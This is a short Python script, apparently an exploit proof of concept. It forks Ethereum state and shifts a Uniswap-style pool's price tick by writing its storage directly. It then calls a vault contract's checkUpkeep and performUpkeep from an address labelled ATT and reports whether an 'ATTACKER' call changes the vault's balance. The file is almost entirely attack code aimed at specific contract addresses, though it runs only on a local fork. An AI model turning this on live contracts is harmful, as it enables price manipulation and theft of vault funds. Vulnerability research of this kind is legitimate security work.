import sys, importlib, math; sys.path.insert(0,'scripts')
import fork; importlib.reload(fork)
from eth_utils import to_checksum_address, keccak
from eth_abi import encode as abienc, decode as abidec
V="0xb8a203626169e418982a2cb69f920c07c93a11b3"; ATT=fork.ATT
POOL=to_checksum_address("0x0f338ec12d3f7c3d77a4b9fcc1f95f3fb6ad0ea6")
evm=fork.new_evm()
def cv(to,sig,types=None,args=None):
    data=keccak(text=sig)[:4]+(abienc(types,args) if types else b"")
    return bytes(evm.message_call(caller=to_checksum_address(ATT),to=to_checksum_address(to),calldata=list(data)))
def bal(): return int.from_bytes(cv(V,"balance()"),'big')
def checkup():
    try: return abidec(["bool","bytes"], cv(V,"checkUpkeep(bytes)",["bytes"],[b""]))
    except Exception as e: return ("ERR",str(e)[:100])
# warm
b=bal(); cu=checkup()
s0=evm.storage(POOL,0); sqrt=s0&((1<<160)-1); tick=(s0>>160)&((1<<24)-1)
if tick>=1<<23: tick-=1<<24
print(f"baseline: balance {b/1e18:.4f} tick {tick} checkUpkeep {cu[0]}", flush=True)
snap=evm.snapshot()
for label, dtick in [("spot +2500t (up, out of range)",2500), ("spot -3500t (down, out of range)",-3500), ("spot +1500t",1500)]:
    evm.revert(snap); snap=evm.snapshot()
    nt=(tick+dtick)&((1<<24)-1); nsq=int(sqrt*math.sqrt(1.0001**dtick))
    ns=(s0 & ~((1<<160)-1))|nsq; ns=(ns & ~(((1<<24)-1)<<160))|(nt<<160)
    evm.insert_account_storage(POOL,0,ns)
    cu=checkup()
    print(f"{label}: checkUpkeep needed={cu[0] if cu[0] not in ('ERR',) else 'ERR:'+cu[1]}", flush=True)
    if cu[0]==True:
        b1=bal()
        try:
            cv(V,"performUpkeep(bytes)",["bytes"],[cu[1]])
            b2=bal()
            print(f"   >>> performUpkeep from ATTACKER OK: balance {b1/1e18:.4f}->{b2/1e18:.4f} delta {(b2-b1)/1e18:+.4f} ({100*(b2-b1)/b1:+.3f}%)", flush=True)
        except Exception as e:
            print(f"   performUpkeep REVERT: {str(e)[:130]}", flush=True)
print("DONE", flush=True)
